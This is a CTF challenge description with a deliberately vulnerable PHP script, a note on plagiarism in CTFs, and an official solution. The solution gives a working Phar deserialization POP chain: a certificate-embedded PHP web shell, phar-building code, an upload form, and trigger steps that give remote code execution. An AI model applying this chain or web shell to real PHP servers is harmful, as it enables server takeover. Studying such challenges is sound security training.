### Summary
Phar deserialization POP chain (idea "borrowed" from [BabyCake](https://github.com/orangetw/My-CTF-Web-Challenges#baby-cake) by Orange Tsai)

### Info
[Source code](../tree/master/2019/php/tangerine/)

```
<?php 
class Marmalade { 
    var $spice; 
    var $salt; 

    function __construct($spice, $salt = "") { 
        $this->spice = $spice; 
        $this->salt = $salt; 
    } 

    function __destruct() { 
        $GLOBALS["file"] = @($this->salt . "file")(...$this->spice); 
    } 

    function __toString() { 
        return @(string) $this->salt; 
    } 
} 

($_=@$_GET["🍊"]) ? new Marmalade([$_]) : (isset($_) ? new Marmalade([$_=@$_FILES[0]["tmp_name"], "tmp/" . new Marmalade([$_]) . hash($_="sha256", @implode($_, $file)) . ".$_"], "move_uploaded_") : new Marmalade([__FILE__], "highlight_"));
```

Solved: 1 / 32

* If you have the query string `🍊=somefile`, it will end up with running `file("somefile")`
* If you have the query string `🍊=0`, it will step into the second condition that allows you to upload a file with form input name `0` to `tmp/` with constraints on the file name
* Otherwise it will display the source code of the script

### Description
Originally, Envy's fruit should be grapes (i.e. sour grapes). But grape is used for wrath as well, so I chose another one. As someone suggested that I'm Hong Kong's Orange (i.e. Orange Tsai), so I used tangerine, which is the emoji used by him, for the challenge to show that I envy him (probably? I work in academia so I should "envy" John von Neumann instead). 

Unlike other sins, you need other person to be envious (You won't envy yourself I guess). The major issue in CTFs that involves third party is plagiarism, and I have seen quite a number of CTFs that directly copy questions from others. When a complicated question is solved within a few minutes, it turns out that the solution is finding the flag from Google. Anyway, I don't like plagiarism, but to show the idea, I borrow some techniques related to Orange for this question. It also happens in [CSAW CTF Qual 2017](https://ctftime.org/task/4645) and it is totally fine.   

Reminders for CTF authors who want to copy: change the question after you copy...

### Official Solution
<details><summary>Spoiler alert</summary>

* If we can deserialize the object, then we can control `spice` and `salt` and execute any functions that end with `file` by `($this->salt . "file")(...$this->spice)`.
* `move_uploaded_file` was used before. Although it is useful, you will need to brute force the `tmp_name`...
* `openssl_x509_export_to_file` looks good. You can input a string and output a certificate file with any file name. The verbosity option (notext=false) allows you to write the detail of a certificate to a file. 
* Generate a certificate with an interesting common name (CN):
```
openssl req -x509 -newkey rsa:512 -keyout k.pem -out o.pem -subj '<?=`$_GET[0]`;?>' -nodes
```
* Generate the malicious phar file with that output `o.pem` and also compute the file name:
```
class Marmalade {
	var $spice;
	var $salt;
	function __construct($spice, $salt = "") {
		$this->spice = $spice;
		$this->salt = $salt;
	}
}
$c = "-----BEGIN CERTIFICATE-----
MIIBgjCCASygAwIBAgIJAPEPOLQFiC63MA0GCSqGSIb3DQEBCwUAMBsxGTAXBgNV
BAMMEDw/PWAkX0dFVFswXWA7Pz4wHhcNMTkwNDI5MDkyNTQ5WhcNMTkwNTI5MDky
NTQ5WjAbMRkwFwYDVQQDDBA8Pz1gJF9HRVRbMF1gOz8+MFwwDQYJKoZIhvcNAQEB
BQADSwAwSAJBANYDElgpULV+kmdfpyM2mHDUJbERV60OYqHWbaYAQF2WHkNQjxWD
Q+IEnNTsgFEGJjz3Xu/EzXYBdqO0ZaExkWMCAwEAAaNTMFEwHQYDVR0OBBYEFLxs
Ys4hg0KZWFuV4OF1SpQW6QJkMB8GA1UdIwQYMBaAFLxsYs4hg0KZWFuV4OF1SpQW
6QJkMA8GA1UdEwEB/wQFMAMBAf8wDQYJKoZIhvcNAQELBQADQQCOGN0pW/nOQJ12
GdJ9MCZTsFZFhtJZvV3M7OBrapzOz13gYj6DKTj9u0JDWgpkTCDBhj/HXXlwY9Ly
WINsS72l
-----END CERTIFICATE-----";
$x = new Marmalade([$c, "/var/www/html/tmp/malware.php", false], "openssl_x509_export_to_");
$p = new Phar('malware.phar');
$p->startBuffering();
$p->addFromString("z","");
$p->setStub('<?php __HALT_COMPILER(); ? >');
$p->setMetadata($x);
$p->stopBuffering();
$file = file('malware.phar');
echo hash($_="sha256", @implode($_, $file)) . ".$_";
```
* Upload the phar file with the form:
```
<form action="http://php.checksec.sh:8002/index.php?🍊=0" method="post" enctype="multipart/form-data">
<input type="file" name="0"><input type="submit">
</form>
```
* Trigger deserialization with `🍊=phar:///var/www/html/tmp/[the file name you got]`
* Use your web shell in `/tmp/malware.php`

</details>

### Write-ups
N/A